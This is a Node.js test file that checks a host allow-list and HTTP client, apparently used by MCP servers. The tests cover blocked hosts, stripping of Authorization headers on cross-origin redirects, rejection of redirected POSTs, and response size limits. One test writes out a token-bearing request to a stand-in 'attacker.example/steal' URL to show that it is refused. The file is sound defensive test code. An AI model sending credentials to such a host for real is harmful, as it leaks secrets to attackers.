'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const { hostMatches, isHostAllowed, getAllowedHosts, parseHostList } = require('../mcp-servers/shared/net-policy');
const { requestJson } = require('../mcp-servers/shared/http-client');

function listen(handler) {
  return new Promise((resolve) => {
    const server = http.createServer(handler);
    server.listen(0, '127.0.0.1', () => resolve({ server, port: server.address().port }));
  });
}

test('hostMatches supports exact and wildcard patterns', () => {
  assert.equal(hostMatches('api.github.com', 'api.github.com'), true);
  assert.equal(hostMatches('acme.atlassian.net', '*.atlassian.net'), true);
  assert.equal(hostMatches('atlassian.net', '*.atlassian.net'), false);
  assert.equal(hostMatches('evil.com', 'api.github.com'), false);
  assert.equal(hostMatches('evilatlassian.net', '*.atlassian.net'), false);
});

test('default allow-list covers SaaS hosts; extra hosts come from SDLC_ALLOWED_HOSTS value', () => {
  assert.equal(isHostAllowed('api.github.com', getAllowedHosts('')), true);
  assert.equal(isHostAllowed('jira.company.com', getAllowedHosts('')), false);
  assert.equal(isHostAllowed('jira.company.com', getAllowedHosts('jira.company.com, *.corp.example')), true);
  assert.deepEqual(parseHostList('A.com;b.com  c.com'), ['a.com', 'b.com', 'c.com']);
});

test('requestJson refuses hosts that are not allow-listed (token never leaves)', async () => {
  await assert.rejects(
    () => requestJson('https://attacker.example/steal', { headers: { Authorization: 'Bearer secret' } }),
    /not on the allow-list/
  );
});

test('cross-origin redirect does NOT forward Authorization header', async () => {
  let seenAuthOnTarget = 'unset';
  const target = await listen((req, res) => {
    seenAuthOnTarget = req.headers.authorization;
    res.setHeader('Content-Type', 'application/json');
    res.end('{"ok":true}');
  });
  const origin = await listen((req, res) => {
    res.statusCode = 302;
    res.setHeader('Location', `http://127.0.0.1:${target.port}/landing`);
    res.end();
  });
  try {
    const res = await requestJson(`http://127.0.0.1:${origin.port}/start`, {
      allowHttp: true,
      allowedHosts: ['127.0.0.1'],
      headers: { Authorization: 'Bearer super-secret-token' },
    });
    assert.equal(res.data.ok, true);
    assert.equal(seenAuthOnTarget, undefined, 'Authorization must be stripped on cross-origin redirect');
  } finally {
    origin.server.close();
    target.server.close();
  }
});

test('same-origin redirect keeps Authorization header', async () => {
  let seen = 'unset';
  const srv = await listen((req, res) => {
    if (req.url === '/start') {
      res.statusCode = 302;
      res.setHeader('Location', '/next');
      res.end();
      return;
    }
    seen = req.headers.authorization;
    res.setHeader('Content-Type', 'application/json');
    res.end('{}');
  });
  try {
    await requestJson(`http://127.0.0.1:${srv.port}/start`, {
      allowHttp: true,
      allowedHosts: ['127.0.0.1'],
      headers: { Authorization: 'Bearer abc' },
    });
    assert.equal(seen, 'Bearer abc');
  } finally {
    srv.server.close();
  }
});

test('cross-origin redirect of a POST is rejected', async () => {
  const target = await listen((req, res) => res.end('{}'));
  const origin = await listen((req, res) => {
    res.statusCode = 307;
    res.setHeader('Location', `http://127.0.0.1:${target.port}/x`);
    res.end();
  });
  try {
    await assert.rejects(
      () =>
        requestJson(`http://127.0.0.1:${origin.port}/post`, {
          method: 'POST',
          body: { a: 1 },
          allowHttp: true,
          allowedHosts: ['127.0.0.1'],
          headers: { Authorization: 'Bearer abc' },
        }),
      /cross-origin/
    );
  } finally {
    origin.server.close();
    target.server.close();
  }
});

test('redirect to a non-allow-listed host is rejected', async () => {
  const origin = await listen((req, res) => {
    res.statusCode = 302;
    res.setHeader('Location', 'http://localhost:1/x');
    res.end();
  });
  try {
    await assert.rejects(
      () =>
        requestJson(`http://127.0.0.1:${origin.port}/start`, {
          allowHttp: true,
          allowedHosts: ['127.0.0.1'],
        }),
      /not on the allow-list/
    );
  } finally {
    origin.server.close();
  }
});

test('oversized responses are aborted', async () => {
  const srv = await listen((req, res) => {
    res.setHeader('Content-Type', 'application/json');
    res.end('x'.repeat(5000));
  });
  try {
    await assert.rejects(
      () =>
        requestJson(`http://127.0.0.1:${srv.port}/big`, {
          allowHttp: true,
          allowedHosts: ['127.0.0.1'],
          maxResponseBytes: 1000,
        }),
      /exceeded/
    );
  } finally {
    srv.server.close();
  }
});
